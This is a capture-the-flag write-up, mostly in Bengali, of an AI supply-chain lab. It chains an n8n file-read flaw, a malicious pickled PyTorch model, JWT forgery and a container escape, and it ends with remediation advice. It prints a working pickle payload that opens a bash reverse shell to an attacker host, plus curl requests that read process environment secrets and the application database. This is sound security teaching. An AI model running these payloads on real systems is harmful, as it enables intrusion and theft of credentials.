# TryHackMe: Cypheron — Technical Penetration Testing Write-up

* **Platform:** TryHackMe
* **Room Name:** Cypheron (2026: An AI Odyssey)
* **Difficulty:** Insane
* **Categories:** AI Supply Chain Security, Model Reverse Engineering, Unsafe Deserialization (RCE), LFI (CVE-2026-21858), JWT Forgery, Container Escape

---

## ১. (Executive Summary)
Cypheron is an advanced laboratory environment where multiple complex vulnerabilities within an AI-driven infrastructure—spanning its supply chain and workflow automation systems—have been analyzed. This assessment involved identifying neural backdoors hidden within PyTorch models, achieving Remote Code Execution (RCE) via insecure Pickle deserialization, and exploiting the CVE-2026-21858 (LFI) vulnerability in n8n (v1.120.4) to perform JWT forgery and container escape, ultimately gaining full root access to the entire system.


## ২. রিকন এবং নেটওয়ার্ক এনুমারেশন (Reconnaissance & Scanning)
প্রাথমিক ধাপে টার্গেট সিস্টেমের অ্যাটাক সারফেস (Attack Surface) নির্ধারণ করতে Nmap ব্যবহার করে সার্ভিস ও ভার্সন স্ক্যান পরিচালনা করা হয়:

```bash
nmap -sC -sV -p- -T4 -oN nmap_cypheron.txt <Target-IP>
```

### পর্যবেক্ষণ ও ফলাফল:

| সার্ভিস / কম্পোনেন্ট | এন্ডপয়েন্ট / পোর্ট | বিবরণ ও প্রাথমিক পর্যবেক্ষণ |
| :--- | :--- | :--- |
| **ML Inference Node** | `/vendor/push` | ভেন্ডর মডেল আপডেট গ্রহণকারী API এন্ডপয়েন্ট। |
| **n8n Automation** | Web UI (`v1.120.4`) | ওয়ার্কফ্লো অটোমেশন প্ল্যাটফর্ম, যাতে পাবলিক ফর্ম `/form/file-processor` চালু আছে। |
| **Model Artifact** | `signal_classifier.pt` | অফলাইন বিশ্লেষণের জন্য প্রদত্ত PyTorch মডেল ফাইল। |

---

## ৩. দুর্বলতা বিশ্লেষণ (Vulnerability Analysis)

### ক) Trojaned ML Model এবং Neural Implant বিশ্লেষণ
PyTorch `.pt` ফাইলটি মূলত একটি ZIP আর্কাইভ ফরম্যাট। এটি এক্সট্র্যাক্ট করে এর ইন্টারনাল স্ট্রাকচার ও ওয়েট টেনসর (`_calibration_constants`) রিভার্স-ইঞ্জিনিয়ারিং করা হয়:

```bash
unzip signal_classifier.pt -d extracted_model/
```
বিশ্লেষণে দেখা যায়, মডেলটির ভেতরে একটি ট্রিগার-ভিত্তিক নিউরাল ইমপ্ল্যান্ট (Backdoor) এম্বেড করা রয়েছে। এছাড়া ইনফারেন্স সার্ভারের `/vendor/push` এন্ডপয়েন্টটি কোনো ক্রিপ্টোগ্রাফিক সিগনেচার যাচাই ছাড়াই সরাসরি `torch.load()` ফাংশন ব্যবহার করে মডেল লোড করে।

### খ) n8n Local File Inclusion (CVE-2026-21858)
ওয়েব অ্যাপ্লিকেশনটির `/form/file-processor` এন্ডপয়েন্টটি **CVE-2026-21858** দুর্বলতায় আক্রান্ত, যা আনঅথেনটিকেটেড আর্বিট্রারি ফাইল রিড (LFI) করার সুযোগ দেয়। এই দুর্বলতা কাজে লাগিয়ে এনভায়রনমেন্ট ভেরিয়েবল এবং SQLite ডেটাবেস সংগ্রহ করা হয়:

```bash
# এনভায়রনমেন্ট ভেরিয়েবল থেকে এনক্রিপশন কী সংগ্রহ
curl -s -X POST http://<Target-IP>/form/file-processor \
     -H "Content-Type: application/json" \
     -d '{"filePath": "/proc/1/environ"}' | tr '\0' '\n'

# n8n ডেটাবেস ফাইল ডাউনলোড
curl -s -X POST http://<Target-IP>/form/file-processor \
     -H "Content-Type: application/json" \
     -d '{"filePath": "/home/node/.n8n/database.sqlite"}' --output database.sqlite
```

---

## ৪. এক্সপ্লয়টেশন এবং ইনিশিয়াল অ্যাক্সেস (Exploitation & Initial Access)

### ধাপ ১: Unsafe Pickle Deserialization (RCE)
`torch.load()` ব্যাকএন্ডে Python-এর `pickle` মডিউল ব্যবহার করায় আর্বিট্রারি কোড এক্সিকিউশন সম্ভব। নিচের PoC স্ক্রিপ্টের মাধ্যমে একটি ম্যালিশিয়াস `.pt` পেলোড তৈরি করে `/vendor/push` এন্ডপয়েন্টে পাঠানো হয়:

```python
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        cmd = "bash -c 'bash -i >& /dev/tcp/<Attacker-IP>/4444 0>&1'"
        return (os.system, (cmd,))

torch.save(MaliciousPayload(), "exploit_model.pt")
```
পেলোডটি আপলোড করার সাথে সাথেই লিসেনারে রিভার্স শেল পাওয়া যায় এবং `/etc/c2-hint.txt` থেকে প্রথম ধাপের ফ্ল্যাগ ও C2 তথ্য উদ্ধার করা হয়।

### ধাপ ২: Admin JWT Forgery এবং Webhook RCE
LFI-এর মাধ্যমে প্রাপ্ত `database.sqlite` থেকে অ্যাডমিন ইউজারের তথ্য (`ID`, `Email`, `Password Hash`) এবং `/proc/1/environ` থেকে `N8N_ENCRYPTION_KEY` ব্যবহার করে একটি বৈধ **Admin Session JWT** জাল (Forge) করা হয়। 

পরবর্তীতে এই টোকেন দিয়ে অ্যাডমিন ড্যাশবোর্ডে প্রবেশ করে একটি অভ্যন্তরীণ ওয়ার্কফ্লো (`secret-webhook`) সক্রিয় ও ট্রিগার করার মাধ্যমে কন্টেইনারের ভেতরে কমান্ড এক্সিকিউশন (RCE) নিশ্চিত করা হয়।

---

## ৫. প্রিভিলেজ এসকেলেশন এবং কন্টেইনার এস্কেপ (Privilege Escalation)
কন্টেইনার এনভায়রনমেন্টে প্রবেশের পর লোকাল ফাইল সিস্টেম ও কনফিগারেশন স্ক্রিপ্ট অডিট করা হয়:

```bash
ls -la /
cat /setup.sh
```
অডিটে দেখা যায়, `/setup.sh` ফাইলে হোস্ট সিস্টেমের `root` পাসওয়ার্ড প্লেইন-টেক্সটে হার্ডকোড করা আছে এবং কন্টেইনারটিতে হোস্ট ফাইল সিস্টেম মাউন্ট করা রয়েছে। প্রাপ্ত ক্রেডেনশিয়াল এবং মাউন্ট পাথ ব্যবহার করে হোস্টের `root` ফ্ল্যাগ সংগ্রহ করা হয়:

```bash
cat /host-root/flag.txt
```
* **User / C2 Flag:** `THM{******}`
* **Root Flag:** `THM{******}` *(নিরাপত্তার স্বার্থে প্রকৃত ফ্ল্যাগ মাস্ক করা হয়েছে)*

---

## ৬. নিরাপত্তা সুপারিশ এবং শিক্ষণীয় বিষয় (Remediation & Key Takeaways)
* **Safe Model Serialization:** PyTorch-এর `torch.load()` বা `pickle` ব্যবহারের পরিবর্তে **`safetensors`** ফরম্যাট ব্যবহার করতে হবে, যা কেবল টেনসর ডেটা সংরক্ষণ করে এবং কোনো এক্সিকিউটেবল কোড রান হতে দেয় না।
* **Model Integrity Verification:** রিমোট এন্ডপয়েন্টে (`/vendor/push`) যেকোনো মডেল আপলোডের আগে SHA-256 হ্যাশ এবং ক্রিপ্টোগ্রাফিক ডিজিটাল সিগনেচার যাচাই করা বাধ্যতামূলক করতে হবে।
* **Patch Management:** **CVE-2026-21858** প্রতিরোধে n8n ইনস্ট্যান্সটি অবিলম্বে সর্বশেষ প্যাচকৃত সংস্করণে আপগ্রেড করতে হবে।
* **Secrets & Container Hardening:** প্রোডাকশন কন্টেইনার ইমেজে কখনোই `/setup.sh`-এর মতো সেটআপ স্ক্রিপ্ট বা হার্ডকোডেড পাসওয়ার্ড রাখা উচিত নয় এবং কন্টেইনারে অপ্রয়োজনীয় হোস্ট ফাইল সিস্টেম মাউন্ট বন্ধ রাখতে হবে।

